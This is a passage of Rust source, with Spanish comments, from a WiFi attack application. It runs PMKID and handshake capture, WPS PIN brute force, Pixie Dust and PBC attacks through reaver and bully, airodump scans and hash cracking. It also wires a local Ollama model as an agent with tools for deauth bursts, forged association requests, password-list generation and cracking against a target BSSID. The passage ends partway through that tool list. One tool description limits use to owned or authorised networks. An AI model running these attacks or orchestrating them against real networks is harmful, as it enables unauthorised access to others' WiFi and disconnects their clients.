        if let Some(prev) = map.insert(attack_id.to_string(), child) {
            let _ = prev.kill();
        }
    }
    if let Some(t) = timeout_secs {
        let app2 = app.clone();
        let id2 = attack_id.to_string();
        tokio::spawn(async move {
            tokio::time::sleep(std::time::Duration::from_secs(t)).await;
            let st = app2.state::<AppState>();
            let still_mine = st.run_generations.lock().unwrap()
                .get(&id2).copied() == Some(my_gen);
            if !still_mine { return; }
            let child = st.running_attacks.lock().unwrap().remove(&id2);
            if let Some(ch) = child {
                let _ = ch.kill();
            }
        });
    }
    let mut stdout = String::new();
    let mut stderr = String::new();
    let mut exit_code = None;
    // Coalescencia del streaming: los chunks del pipe se acumulan y se emiten
    // como máximo ~8 veces/s (o cada 4 KB). Un evento por chunk saturaba el
    // hilo principal del WebView y bloqueaba los clics (cambio de pestaña).
    const FLUSH_BYTES: usize = 8192;
    const FLUSH_MS: u128 = 120;
    let mut pend_out = String::new();
    let mut pend_err = String::new();
    let mut last_flush = std::time::Instant::now();
    macro_rules! flush_pending {
        () => {{
            flush_buffers(app, attack_id, &mut pend_out, &mut pend_err);
            last_flush = std::time::Instant::now();
        }};
    }
    while let Some(event) = rx.recv().await {
        match event {
            CommandEvent::Stdout(data) => {
                let txt = String::from_utf8_lossy(&data);
                stdout.push_str(&txt);
                pend_out.push_str(&txt);
                if pend_out.len() + pend_err.len() >= FLUSH_BYTES
                    || last_flush.elapsed().as_millis() >= FLUSH_MS
                {
                    flush_pending!();
                }
            }
            CommandEvent::Stderr(data) => {
                let txt = String::from_utf8_lossy(&data);
                stderr.push_str(&txt);
                pend_err.push_str(&txt);
                if pend_out.len() + pend_err.len() >= FLUSH_BYTES
                    || last_flush.elapsed().as_millis() >= FLUSH_MS
                {
                    flush_pending!();
                }
            }
            CommandEvent::Terminated(status) => {
                flush_buffers(app, attack_id, &mut pend_out, &mut pend_err);
                exit_code = status.code;
                break;
            }
            CommandEvent::Error(err) => {
                stderr.push_str(&format!("Error: {}", err));
                let _ = app.emit("attack-error", serde_json::json!({
                    "id": attack_id,
                    "error": err.to_string()
                }));
                break;
            }
            _ => {}
        }
    }
    // Resto pendiente (procesos que terminan con salida < FLUSH_BYTES).
    flush_buffers(app, attack_id, &mut pend_out, &mut pend_err);
    {
        // Solo retirar la entrada si sigue siendo ESTE lanzamiento: si una
        // ejecución más nueva reutilizó el id, su child no debe perder el
        // registro (quedaría inmatable).
        let still_mine = state.run_generations.lock().unwrap()
            .get(attack_id).copied() == Some(my_gen);
        if still_mine {
            let mut map = state.running_attacks.lock().unwrap();
            map.remove(attack_id);
        }
    }
    let success = exit_code == Some(0);
    // Emit final event
    let _ = app.emit("attack-completed", serde_json::json!({
        "id": attack_id,
        "success": success,
        "stdout": stdout.clone(),
        "stderr": stderr.clone(),
        "exit_code": exit_code
    }));
    CmdResponse { success, output: stdout, stderr, exit_code }
}

/// Cancelar un ataque en background por su ID
#[command]
pub async fn cancel_attack(state: State<'_, AppState>, attack_id: String) -> Result<CmdResponse, String> {
    // Marcar la bandera del plan/bruta ANTES de matar el proceso: si solo se
    // mata el hashcat, el plan puede leer el exit code como «agotada» y anotar
    // un falso negativo en el registro E0-33 (o relanzar la tanda). Con la
    // bandera puesta, el bucle devuelve «cancelado» sin registrar nada.
    if attack_id == "crack_plan" { crate::crack_plan::request_plan_cancel(); }
    if attack_id == "crack_bruteforce" { crate::crack_plan::request_bruteforce_cancel(); }
    let mut map = state.running_attacks.lock().unwrap();
    if let Some(child) = map.remove(&attack_id) {
        let _ = child.kill();
        Ok(CmdResponse {
            success: true,
            output: format!("Ataque '{}' cancelado.", attack_id),
            stderr: String::new(),
            exit_code: Some(-1),
        })
    } else {
        Ok(CmdResponse {
            success: false,
            output: format!("No se encontró ataque activo con ID '{}'", attack_id),
            stderr: String::new(),
            exit_code: None,
        })
    }
}


/// PMKID Capture en background
#[command]
pub async fn pmkid_capture_bg(app: AppHandle, state: State<'_, AppState>, bssid: String, channel: Option<u8>, duration_seconds: Option<u64>, iface: Option<String>) -> Result<CmdResponse, String> {
    let attack_id = format!("pmkid_{}", bssid.replace(':', ""));
    let prog = tool_path("HCXDUMPTOOL_PATH", "hcxdumptool.exe");
    let ch = channel.unwrap_or(1);
    let dur = duration_seconds.unwrap_or(120);
    let outfile = format!("capture_{}.pcapng", bssid.replace(':', ""));
    let (iface_in, iface_warn) = resolve_iface(iface, "wlan0mon");
    let mut args = vec![
        "--fcs".into(), "--enable_status=1".into(), "--status_interval=5000".into(),
        "-i".into(), iface_in.clone(),
        "-t".into(), dur.to_string(),
        "-w".into(), outfile.clone(), "--bssid".into(), bssid.clone(),
    ];
    if ch > 0 { args.push("--channel".into()); args.push(ch.to_string()); }
    let r = run_bin_bg(&app, &state, &attack_id, prog.to_str().unwrap_or("hcxdumptool.exe"), &args).await;
    let mut body = format!("Binario: {}\nArchivo: {}\nInterface: {}\n\n{}", prog.display(), outfile, iface_in, r.output);
    body = with_iface_warn(body, &iface_warn);
    Ok(CmdResponse { success: r.success, output: wrap(&format!("PMKID Capture BG · {} · Canal={} · {}s", bssid, ch, dur), &body, r.success), stderr: r.stderr, exit_code: r.exit_code })
}

/// Handshake Capture en background
#[command]
pub async fn capture_handshake_bg(app: AppHandle, state: State<'_, AppState>, bssid: String, essid: Option<String>, channel: Option<u8>, duration_seconds: Option<u64>, iface: Option<String>) -> Result<CmdResponse, String> {
    let attack_id = format!("handshake_{}", bssid.replace(':', ""));
    let dur = duration_seconds.unwrap_or(60);
    let ch = channel.unwrap_or(1);
    let bssid_clean = bssid.replace(':', "");
    let pcap = format!("handshake_{}.pcapng", bssid_clean);
    let hccapx = format!("handshake_{}.hccapx", bssid_clean);
    let (iface_in, iface_warn) = resolve_iface(iface, "wlan0mon");
    let mut args = vec![
        "--fcs".into(), "--enable_status=1".into(), "--status_interval=5000".into(),
        "-i".into(), iface_in.clone(),
        "-t".into(), dur.to_string(),
        "-w".into(), pcap.clone(), "--bssid".into(), bssid.clone(),
        "--channel".into(), ch.to_string(),
    ];
    if let Some(ref e) = essid { args.push("--essid".into()); args.push(e.clone()); }
    let prog = tool_path("HCXDUMPTOOL_PATH", "hcxdumptool.exe");
    let cap = run_bin_bg(&app, &state, &attack_id, prog.to_str().unwrap_or("hcxdumptool.exe"), &args).await;
    let conv = if cap.success {
        convert_capture(&app, &pcap, &hccapx).await
    } else { CmdResponse { success: false, output: cap.output.clone(), stderr: cap.stderr.clone(), exit_code: cap.exit_code } };
    let ok = conv.success;
    let mut body = format!("Interface: {}\n\nPaso 1 — Captura:\n{}\n\n{}\n", iface_in, cap.output, conv.output);
    body = with_iface_warn(body, &iface_warn);
    Ok(CmdResponse { success: ok, output: wrap(&format!("Handshake Capture BG · {} · Canal={} · {}s", bssid, ch, dur), &body, ok), stderr: format!("{}\n{}", cap.stderr, conv.stderr), exit_code: conv.exit_code })
}

/// Scan Airodump en background
#[command]
pub async fn scan_airodump_bg(app: AppHandle, state: State<'_, AppState>, bssid_filter: Option<String>, channel_filter: Option<u8>, duration_secs: Option<u64>, iface: Option<String>) -> Result<CmdResponse, String> {
    let attack_id = "airodump_scan".to_string();
    let prog = tool_path("AIRODUMP_PATH", "airodump-ng.exe");
    let ch = channel_filter.unwrap_or(0);
    let dur = duration_secs.unwrap_or(60).clamp(5, 600);
    let (iface_in, iface_warn) = resolve_iface(iface, "wlan0mon");
    let mut args = vec!["--write-interval".into(), "1000".into(), "--output-format".into(), "csv".into()];
    if ch > 0 { args.push("--channel".into()); args.push(ch.to_string()); }
    if let Some(ref b) = bssid_filter { args.push("--bssid".into()); args.push(b.clone()); }
    args.push(iface_in.clone());
    // Watchdog = duración pedida (airodump no termina solo; cancelable ■).
    let r = run_bin_bg_opts(&app, &state, &attack_id, prog.to_str().unwrap_or("airodump-ng.exe"), &args, Some(dur)).await;
    let body = format!("Binario: {}\nCanal: {}  Duración: {}s\nInterface: {}\n\n{}", prog.display(), if ch > 0 { ch.to_string() } else { "todos".into() }, dur, iface_in, r.output);
    let body = with_iface_warn(body, &iface_warn);
    let ok = r.success || r.output.contains("BSSID");
    Ok(CmdResponse { success: ok, output: wrap("AIRODUMP Scan BG", &body, ok), stderr: r.stderr, exit_code: r.exit_code })
}

/// WPS PIN Bruteforce en background (Opcion C: bully si existe, si no reaver)
#[command]
pub async fn wps_pin_bruteforce_bg(app: AppHandle, state: State<'_, AppState>, bssid: String, interface: String, channel: Option<u8>) -> Result<CmdResponse, String> {
    let attack_id = format!("wps_{}", bssid.replace(':', ""));
    let (interface, iface_warn) = normalize_wps_iface(&interface).await;
    let ch_warn = pin_channel_best_effort(&interface, channel).await;
    if has_bully() {
        let prog = bully_bin();
        let prog_s = prog.to_str().unwrap_or("bully.exe").to_string();
        let args = vec!["-b".into(), bssid.clone(), interface.clone()];
        let r = run_bin_bg(&app, &state, &attack_id, &prog_s, &args).await;
        let pin = parse_wps_pin(&r.output);
        let summary = match &pin {
            Some(p) => format!("OK PIN:{} | {}", p, r.output.lines().filter(|l| l.to_lowercase().contains("pin:")).collect::<Vec<_>>().join("\n")),
            None => format!("bully BG ejecutado. {}", r.output.lines().take(20).collect::<Vec<_>>().join("\n")),
        };
        let summary = with_opt_warn(summary, &iface_warn);
        let summary = with_opt_warn(summary, &ch_warn);
        // Éxito honesto = PIN parseado (exit 0 sin PIN no es éxito).
        let ok = pin.is_some();
        return Ok(CmdResponse { success: ok, output: wrap(&format!("WPS Bruteforce BG bully {} {}", bssid, interface), &summary, ok), stderr: r.stderr, exit_code: r.exit_code });
    }
    let prog_s = reaver_cmd();
    let inj = crate::capture::check_injection_capability(interface.clone()).await;
    let inj_warn = if inj.supported { None } else {
        Some(format!("⚠️ Inyección no disponible en esta interfaz.\n{}\nSugerencia: usa el motor WSL2 en la UI.", inj.message))
    };
    let mut args = vec!["-i".into(), interface.clone(), "-b".into(), bssid.clone(), "-vv".into(), "-L".into(), "-F".into()];
    if let Some(ch) = channel { args.push("-c".into()); args.push(ch.to_string()); }
    let r = run_bin_bg(&app, &state, &attack_id, &prog_s, &args).await;
    let pin = parse_wps_pin(&r.output);
    let mut summary = match &pin {
        Some(p) => format!("OK PIN:{} (reaver fallback BG) | {}", p, r.output.lines().take(20).collect::<Vec<_>>().join("\n")),
        None => "reaver BG ejecutado (bully.exe no encontrado, fallback).".into(),
    };
    summary = with_opt_warn(summary, &iface_warn);
    summary = with_opt_warn(summary, &ch_warn);
    summary = with_opt_warn(summary, &inj_warn);
    // Éxito honesto = PIN parseado (exit 0 sin PIN no es éxito).
    let ok = pin.is_some();
    Ok(CmdResponse { success: ok, output: wrap(&format!("WPS Bruteforce BG reaver {} {}", bssid, interface), &summary, ok), stderr: r.stderr, exit_code: r.exit_code })
}

/// WPS bruteforce reaver en background (ruta por defecto Windows)
#[command]
pub async fn wps_bruteforce_reaver_bg(app: AppHandle, state: State<'_, AppState>, bssid: String, iface: Option<String>, channel: Option<u8>) -> Result<CmdResponse, String> {
    let attack_id = format!("wpsr_{}", bssid.replace(':', ""));
    let raw = iface.unwrap_or_else(|| "wlan0".into());
    let (iface_in, iface_warn) = normalize_wps_iface(&raw).await;
    let prog_s = reaver_cmd();
    let ch_warn = pin_channel_best_effort(&iface_in, channel).await;
    let inj = crate::capture::check_injection_capability(iface_in.clone()).await;
    let inj_warn = if inj.supported { None } else {
        Some(format!("⚠️ Inyección no disponible en esta interfaz.\n{}\nSugerencia: usa la opción WSL2 en la UI para ejecutar reaver en Linux.", inj.message))
    };
    let mut args = vec!["-i".into(), iface_in.clone(), "-b".into(), bssid.clone(), "-vv".into(), "-L".into(), "-F".into()];
    if let Some(ch) = channel { args.push("-c".into()); args.push(ch.to_string()); }
    let r = run_bin_bg(&app, &state, &attack_id, &prog_s, &args).await;
    let pin = parse_wps_pin(&r.output);
    let mut out = with_opt_warn(r.output, &iface_warn);
    out = with_opt_warn(out, &ch_warn);
    out = with_opt_warn(out, &inj_warn);
    // Éxito honesto = PIN parseado (exit 0 sin PIN no es éxito).
    let ok = pin.is_some();
    Ok(CmdResponse { success: ok, output: wrap(&format!("WPS reaver BG {}", bssid), &out, ok), stderr: r.stderr, exit_code: r.exit_code })
}

/// Wash scan en background
#[command]
pub async fn wash_scan_bg(app: AppHandle, state: State<'_, AppState>, iface: Option<String>, channel: Option<u8>) -> Result<CmdResponse, String> {
    let attack_id = "wash_scan".to_string();
    let raw = iface.unwrap_or_else(|| "wlan0".into());
    let (iface_in, iface_warn) = normalize_wps_iface(&raw).await;
    let prog = tool_path("WASH_PATH", "wash.exe");
    let prog_s = prog.to_str().unwrap_or("wash.exe").to_string();
    let ch_warn = pin_channel_best_effort(&iface_in, channel).await;
    let mut args = vec!["-i".into(), iface_in.clone()];
    if let Some(ch) = channel { args.push("-c".into()); args.push(ch.to_string()); }
    args.push("-F".into());
    // survey nunca termina solo → watchdog (ver run_bin_bg_opts).
    let timeout = if channel.is_some() { 30 } else { 60 };
    let r = run_bin_bg_opts(&app, &state, &attack_id, &prog_s, &args, Some(timeout)).await;
    let entries = parse_wash(&r.output);
    let body = format!("Redes WPS: {}\n\n{}", entries.len(), r.output);
    let body = with_opt_warn(body, &iface_warn);
    let body = with_opt_warn(body, &ch_warn);
    // Éxito honesto = filas reales parseadas (el kill del timeout es esperado).
    let ok = !entries.is_empty();
    Ok(CmdResponse { success: ok, output: wrap("Wash Scan BG", &body, ok), stderr: r.stderr, exit_code: r.exit_code })
}

/// WPS PBC en background (reaver.exe -S)
#[command]
pub async fn wps_pbc_attack_bg(app: AppHandle, state: State<'_, AppState>, bssid: String, iface: Option<String>, channel: Option<u8>) -> Result<CmdResponse, String> {
    let attack_id = format!("wpspbc_{}", bssid.replace(':', ""));
    let raw = iface.unwrap_or_else(|| "wlan0".into());
    let (iface_in, iface_warn) = normalize_wps_iface(&raw).await;
    let prog_s = reaver_cmd();
    let ch_warn = pin_channel_best_effort(&iface_in, channel).await;
    let inj = crate::capture::check_injection_capability(iface_in.clone()).await;
    let inj_warn = if inj.supported { None } else {
        Some(format!("⚠️ Inyección no disponible en esta interfaz.\n{}\nSugerencia: usa el motor WSL2 en la UI.", inj.message))
    };
    let mut args = vec!["-i".into(), iface_in.clone(), "-b".into(), bssid.clone(), "-S".into(), "-vv".into(), "-L".into(), "-F".into()];
    if let Some(ch) = channel { args.push("-c".into()); args.push(ch.to_string()); }
    let r = run_bin_bg(&app, &state, &attack_id, &prog_s, &args).await;
    let pin = parse_wps_pin(&r.output);
    let mut summary = match &pin {
        Some(p) => format!("OK PIN:{} | {}", p, r.output.lines().take(20).collect::<Vec<_>>().join("\n")),
        None => format!("PBC BG ejecutado. {}", r.output.lines().take(20).collect::<Vec<_>>().join("\n")),
    };
    summary = with_opt_warn(summary, &iface_warn);
    summary = with_opt_warn(summary, &ch_warn);
    summary = with_opt_warn(summary, &inj_warn);
    // Éxito honesto = PIN parseado (mismo criterio que la vía síncrona).
    let ok = pin.is_some();
    Ok(CmdResponse { success: ok, output: wrap(&format!("WPS PBC BG {}", bssid), &summary, ok), stderr: r.stderr, exit_code: r.exit_code })
}

/// WPS Pixie Dust en background (reaver.exe -K 1)
#[command]
pub async fn wps_pixiedust_bg(app: AppHandle, state: State<'_, AppState>, bssid: String, iface: Option<String>, channel: Option<u8>) -> Result<CmdResponse, String> {
    let attack_id = format!("wpspix_{}", bssid.replace(':', ""));
    let raw = iface.unwrap_or_else(|| "wlan0".into());
    let (iface_in, iface_warn) = normalize_wps_iface(&raw).await;
    let prog_s = reaver_cmd();
    let ch_warn = pin_channel_best_effort(&iface_in, channel).await;
    let inj = crate::capture::check_injection_capability(iface_in.clone()).await;
    let inj_warn = if inj.supported { None } else {
        Some(format!("⚠️ Inyección no disponible en esta interfaz.\n{}\nSugerencia: usa el motor WSL2 en la UI.", inj.message))
    };
    let mut args = vec!["-i".into(), iface_in.clone(), "-b".into(), bssid.clone(), "-K".into(), "1".into(), "-vv".into(), "-L".into(), "-F".into()];
    if let Some(ch) = channel { args.push("-c".into()); args.push(ch.to_string()); }
    let r = run_bin_bg(&app, &state, &attack_id, &prog_s, &args).await;
    let pin = parse_wps_pin(&r.output);
    let mut summary = match &pin {
        Some(p) => format!("OK PIN:{} | {}", p, r.output.lines().take(20).collect::<Vec<_>>().join("\n")),
        None => format!("Pixie BG ejecutado. {}", r.output.lines().take(20).collect::<Vec<_>>().join("\n")),
    };
    summary = with_opt_warn(summary, &iface_warn);
    summary = with_opt_warn(summary, &ch_warn);
    summary = with_opt_warn(summary, &inj_warn);
    // Éxito honesto = PIN parseado (mismo criterio que la vía síncrona).
    let ok = pin.is_some();
    Ok(CmdResponse { success: ok, output: wrap(&format!("WPS Pixie BG {}", bssid), &summary, ok), stderr: r.stderr, exit_code: r.exit_code })
}

// ═══════════════════════════════════════════════════════════════════════════════
// LIMPIEZA DE TEMPORALES POST-AUTO-ATTACK
// ═══════════════════════════════════════════════════════════════════════════════
#[derive(Debug, Clone, Serialize)]
pub struct CleanupResult {
    pub deleted: Vec<String>,
    pub kept: Vec<String>,
    pub errors: Vec<String>,
}

#[command]
pub async fn cleanup_temp_files(_app: AppHandle, bssid: Option<String>, keep_results: Option<bool>) -> CleanupResult {
    let base = std::env::current_dir().unwrap_or_else(|_| ".".into());
    let keep_results = keep_results.unwrap_or(true);
    let mut deleted = vec![];
    let mut kept = vec![];
    let mut errors = vec![];

    let patterns: Vec<String> = vec![
        "capture_*.pcapng".into(),
        "handshake_*.pcapng".into(),
        "handshake_*.hccapx".into(),
        "*.22000".into(),
        "*.cracked".into(),
    ];

    for pattern in &patterns {
        let glob_pattern = base.join(pattern).to_string_lossy().into_owned();
        let iter = match glob::glob(&glob_pattern) {
            Ok(it) => it,
            Err(_) => continue,
        };
        for entry in iter {
            match entry {
                Ok(path) => {
                    let path_str = path.to_string_lossy().into_owned();
                    if let Some(ref b) = bssid {
                        let bclean = b.replace(':', "");
                        if !path_str.contains(&bclean) {
                            continue;
                        }
                    }
                    let should_keep = keep_results && (
                        path_str.contains(".cracked") ||
                        path_str.ends_with(".22000") ||
                        path_str.ends_with(".hccapx")
                    );
                    if should_keep {
                        kept.push(path_str);
                    } else {
                        match std::fs::remove_file(&path) {
                            Ok(_) => deleted.push(path_str),
                            Err(e) => errors.push(format!("{}: {}", path_str, e)),
                        }
                    }
                }
                Err(e) => errors.push(format!("glob error: {}", e)),
            }
        }
    }

    CleanupResult { deleted, kept, errors }
}

#[cfg(test)]
mod tests {
    use super::*;

    // Salida REAL de wash.exe medida el 2026-10-01 (sin tabs; columnas
    // BSSID Ch dBm WPS Lck Vendor ESSID; Lck=Yes/No; "(null)"=sin dato).
    const WASH_SAMPLE: &str = "\
BSSID               Ch  dBm  WPS  Lck  Vendor    ESSID
--------------------------------------------------------------------------------
E4:C0:E2:9C:34:D4   11  00  2.0  Yes  Broadcom  Livebox6-34D0
E4:C0:E2:1C:46:00   11  00  2.0  Yes            Libre
94:FC:01:C1:67:CE    1  00  (null)
AA:BB:CC:DD:EE:FF    6  -40  (null)
9C:3C:1B:00:11:22    3  -55  Mi Casa WiFi
CC:D8:43:9F:BC:61   11  00  2.0  No   RalinkTe  sagemcomDEF0_Plus
88:0F:A2:49:39:A4   11  00  2.0  Yes  Broadcom  MIWIFI_APUM
88:0F:A2:49:39:A4   11  00  2.0  Yes  Broadcom  MIWIFI_APUM
";

    #[test]
    fn parse_wash_real_sample() {
        let e = parse_wash(WASH_SAMPLE);
        assert_eq!(e.len(), 7, "dup por BSSID debe colapsar: {:?}", e);
        assert_eq!(e[0].bssid, "E4:C0:E2:9C:34:D4");
        assert_eq!(e[0].channel, Some(11));
        assert_eq!(e[0].rssi, Some(0));
        assert_eq!(e[0].wps_version, "2.0");
        assert!(e[0].wps_locked, "Lck=Yes debe parsear como locked");
        assert_eq!(e[0].essid, "Livebox6-34D0", "vendor no debe colar al ESSID");
        assert_eq!(e[1].wps_version, "2.0");
        assert!(e[1].wps_locked);
        assert_eq!(e[1].essid, "Libre", "sin vendor el ESSID empieza en parts[5]");
        assert_eq!(e[2].wps_version, "");
        assert!(!e[2].wps_locked);
        assert_eq!(e[2].essid, "", "(null) debe mapear a vacío");
        assert_eq!(e[3].essid, "");
        assert_eq!(e[3].channel, Some(6));
        assert_eq!(e[4].essid, "Mi Casa WiFi");
        assert!(!e[4].wps_locked);
        // Vendor truncado por wash a 8 chars ("RalinkTe") → match por prefijo.
        assert_eq!(e[5].bssid, "CC:D8:43:9F:BC:61");
        assert_eq!(e[5].wps_version, "2.0");
        assert!(!e[5].wps_locked, "Lck=No NO debe ser locked");
        assert_eq!(e[5].essid, "sagemcomDEF0_Plus");
        assert_eq!(e[6].bssid, "88:0F:A2:49:39:A4");
        assert!(e[6].wps_locked);
        assert_eq!(e[6].essid, "MIWIFI_APUM");
    }

    #[test]
    fn parse_wash_ignores_header_and_short_lines() {
        assert!(parse_wash("").is_empty());
        assert!(parse_wash("no basura suficiente").is_empty());
        assert!(parse_wash("wash: otra cosa").is_empty());
    }

    #[tokio::test]
    async fn normalize_wps_iface_guid_forms() {
        let g = "{B2449CCC-38E7-4229-9658-A2EFB3C966B6}";
        let want = r"\Device\NPF_WIFI_{B2449CCC-38E7-4229-9658-A2EFB3C966B6}";
        let inputs = [
            g.to_string(),
            format!("NPF_{}", g),
            format!(r"\Device\NPF_{}", g),
            format!(r"\Device\NPF_WIFI_{}", g),
            g.to_lowercase(),
        ];
        for input in &inputs {
            let (dev, warn) = normalize_wps_iface(input).await;
            assert_eq!(dev, want, "input={}", input);
            assert!(warn.is_none(), "input={} warn={:?}", input, warn);
        }
    }
}


#[derive(Debug, Clone, Serialize)]
pub struct OllamaStatus {
    pub available: bool,
    pub models: Vec<String>,
    pub error: Option<String>,
}

#[tauri::command]
pub async fn ollama_check() -> OllamaStatus {
    let client = match reqwest::Client::builder().timeout(std::time::Duration::from_secs(3)).build() {
        Ok(c) => c,
        Err(e) => return OllamaStatus { available: false, models: vec![], error: Some(e.to_string()) },
    };
    match client.get("http://localhost:11434/api/tags").send().await {
        Ok(resp) if resp.status().is_success() => {
            #[derive(serde::Deserialize)]
            struct Tag { name: String }
            #[derive(serde::Deserialize)]
            struct Tags { models: Option<Vec<Tag>> }
            let models = match resp.json::<Tags>().await {
                Ok(t) => t.models.unwrap_or_default().into_iter().map(|m| m.name).collect(),
                Err(e) => return OllamaStatus { available: true, models: vec![], error: Some(e.to_string()) },
            };
            OllamaStatus { available: true, models, error: None }
        }
        Ok(resp) => OllamaStatus { available: false, models: vec![], error: Some(format!("HTTP {}", resp.status())) },
        Err(e) => OllamaStatus { available: false, models: vec![], error: Some(e.to_string()) },
    }
}
#[derive(Debug, Clone, Serialize)]
pub struct OllamaChatResult {
    pub success: bool,
    pub response: String,
    pub error: Option<String>,
}

#[tauri::command]
pub async fn ollama_chat(prompt: String, model: Option<String>) -> OllamaChatResult {
    let client = match reqwest::Client::builder().timeout(std::time::Duration::from_secs(crate::lab_config::num("ollama.chatTimeoutSecs", OLLAMA_CHAT_TIMEOUT_SECS))).build() {
        Ok(c) => c,
        Err(e) => return OllamaChatResult { success: false, response: String::new(), error: Some(e.to_string()) },
    };
    let model = model.unwrap_or_else(|| crate::lab_config::text("ollama.model", OLLAMA_DEFAULT_MODEL));
    let body = serde_json::json!({
        "model": model,
        "prompt": prompt,
        "stream": false
    });
    match client.post("http://localhost:11434/api/generate").json(&body).send().await {
        Ok(resp) if resp.status().is_success() => {
            #[derive(serde::Deserialize)]
            struct Gen { response: Option<String> }
            match resp.json::<Gen>().await {
                Ok(g) => OllamaChatResult { success: true, response: g.response.unwrap_or_default(), error: None },
                Err(e) => OllamaChatResult { success: false, response: String::new(), error: Some(e.to_string()) },
            }
        }
        Ok(resp) => OllamaChatResult { success: false, response: String::new(), error: Some(format!("HTTP {}", resp.status())) },
        Err(e) => OllamaChatResult { success: false, response: String::new(), error: Some(e.to_string()) },
    }
}
#[derive(Debug, Clone, Serialize)]
pub struct ToolCall {
    pub name: String,
    pub arguments: serde_json::Value,
}

#[derive(Debug, Clone, Serialize)]
pub struct OllamaToolsResult {
    pub success: bool,
    pub response: String,
    pub tool_calls: Vec<ToolCall>,
    pub error: Option<String>,
}

/// Config local del orquestador Ollama. Valores MEDIDOS: 180 s de timeout
/// y num_predict=256 permiten tool_calls reales en qwen2.5:7b; hermes3:8b es el
/// default usado por `ollama_tools`. (NOTA: sin sistema de config en Rust; cuando
/// se añada `spec/01`, mover estos valores a él.)
const OLLAMA_DEFAULT_MODEL: &str = "hermes3:8b";
const OLLAMA_TIMEOUT_SECS: u64 = 180;
const OLLAMA_NUM_PREDICT: u32 = 256;
const OLLAMA_TEMPERATURE: f64 = 0.1;
const OLLAMA_CHAT_TIMEOUT_SECS: u64 = 60;

#[tauri::command]
pub async fn ollama_tools(prompt: String, model: Option<String>) -> OllamaToolsResult {
    let client = match reqwest::Client::builder().timeout(std::time::Duration::from_secs(crate::lab_config::num("ollama.timeoutSecs", OLLAMA_TIMEOUT_SECS))).build() {
        Ok(c) => c,
        Err(e) => return OllamaToolsResult { success: false, response: String::new(), tool_calls: vec![], error: Some(e.to_string()) },
    };
    let model = model.unwrap_or_else(|| crate::lab_config::text("ollama.model", OLLAMA_DEFAULT_MODEL));

    // Lista blanca de herramientas del Modo IA (E0-18). Solo pasos del pipeline
    // que pueden ejecutarse de verdad en Windows. NO incluir `deauth` ni
    // `wps_pin`: Npcap no inyecta (err 31/203, medido) y la IA perdería tiempo.
    let tools = serde_json::json!([
        {"type":"function","function":{"name":"scan_networks","description":"Escanea redes WiFi cercanas","parameters":{"type":"object","properties":{}}}},
        {"type":"function","function":{"name":"profile_target","description":"Perfilado informativo del BSSID objetivo","parameters":{"type":"object","properties":{"bssid":{"type":"string"}},"required":["bssid"]}}},
        {"type":"function","function":{"name":"keygen_detect","description":"Detecta keygen de fabricante (Thomson/Comtrend)","parameters":{"type":"object","properties":{"ssid":{"type":"string"}},"required":["ssid"]}}},
        {"type":"function","function":{"name":"detect_adapters","description":"Lista adaptadores WiFi y su GUID para Npcap","parameters":{"type":"object","properties":{}}}},
        {"type":"function","function":{"name":"activate_monitor","description":"Activa modo monitor en la antena","parameters":{"type":"object","properties":{"iface_guid":{"type":"string"},"channel":{"type":"integer"}},"required":["iface_guid"]}}},
        {"type":"function","function":{"name":"capture_packets","description":"Captura paquetes 802.11 en pasivo (pcap) durante duration_seconds","parameters":{"type":"object","properties":{"iface_guid":{"type":"string"},"duration_seconds":{"type":"integer"}},"required":["iface_guid"]}}},
        {"type":"function","function":{"name":"convert_pcap","description":"Convierte un pcap/pcapng a hash .22000","parameters":{"type":"object","properties":{"pcap_path":{"type":"string"}},"required":["pcap_path"]}}},
        {"type":"function","function":{"name":"inspect_hash","description":"Inspecciona un .22000 (PMKID/handshake/ESSID)","parameters":{"type":"object","properties":{"hash_path":{"type":"string"}},"required":["hash_path"]}}},
        {"type":"function","function":{"name":"crack_hash","description":"Lanza el plan de crack sobre un .22000 real","parameters":{"type":"object","properties":{"hash_file":{"type":"string"},"ssid":{"type":"string"},"bssid":{"type":"string"}},"required":["hash_file"]}}},
        {"type":"function","function":{"name":"restore_managed","description":"Devuelve la antena a modo managed al terminar","parameters":{"type":"object","properties":{"iface_guid":{"type":"string"}},"required":["iface_guid"]}}},
        {"type":"function","function":{"name":"deauth_burst","description":"Rafaga de deauth por USB crudo (RT3070) contra el BSSID, con preflight de canal y watcher EAPOL","parameters":{"type":"object","properties":{"bssid":{"type":"string"},"channel":{"type":"integer"},"target_mac":{"type":"string"}},"required":["bssid","channel"]}}},
        {"type":"function","function":{"name":"generate_dictionary","description":"Genera un diccionario real de candidatos del objetivo en tools/wordlists/ y devuelve ruta y numero de lineas","parameters":{"type":"object","properties":{"ssid":{"type":"string"},"bssid":{"type":"string"},"hints":{"type":"string"}},"required":["ssid"]}}},
        {"type":"function","function":{"name":"generate_dictionary_ai","description":"Pide a Ollama (LOCAL) que proponga candidatas de contraseña y escribe un wordlist REAL en tools/wordlists/; devuelve ruta y numero REAL de lineas. Solo redes propias/autorizadas","parameters":{"type":"object","properties":{"ssid":{"type":"string"},"bssid":{"type":"string"},"hints":{"type":"string"},"limit":{"type":"integer"}},"required":["ssid"]}}},
        {"type":"function","function":{"name":"detect_clients","description":"Detecta STAs/clientes REALES asociados a un BSSID desde captura en monitor; imprescindible antes de deautenticar","parameters":{"type":"object","properties":{"iface_guid":{"type":"string"},"bssid":{"type":"string"},"duration_seconds":{"type":"integer"}},"required":["iface_guid","bssid"]}}},
        {"type":"function","function":{"name":"pmkid_probe","description":"FABRICA Association Request por RT3070 WinUSB para provocar PMKID del AP sin cliente; captura con RT73 y devuelve .22000","parameters":{"type":"object","properties":{"ssid":{"type":"string"},"bssid":{"type":"string"},"channel":{"type":"integer"}},"required":["ssid","bssid"]}}},
        // P0 (2026-11-26): herramientas de DIAGNÓSTICO para el orquestador reactivo.
        // Con ellas la IA puede explicar por qué no hay EAPOL (canal, 5 GHz, sin clientes)
        // en vez de lanzar deauth ciegamente. Solo LECTURA, salvo usb_raw_rx (captura).
        {"type":"function","function":{"name":"verify_channel_rf","description":"Verifica por beacons reales el canal del objetivo. Devuelve JSON: success, packets (tramas RX), beacons, dominant, target_hits, rx_alive. rx_alive=false (0 tramas) = la radio NO entrega 802.11 en monitor (RX muerto), no es un canal equivocado. target_hits=0 con rx_alive=true = AP en otro canal/banda. Solo lectura","parameters":{"type":"object","properties":{"guid":{"type":"string"},"secs":{"type":"integer"},"bssid":{"type":"string"}},"required":["guid","bssid"]}}},
        {"type":"function","function":{"name":"usb_raw_status","description":"Comprueba si el RT3070 esta accesible por WinUSB para TX de deauth","parameters":{"type":"object","properties":{}}}},
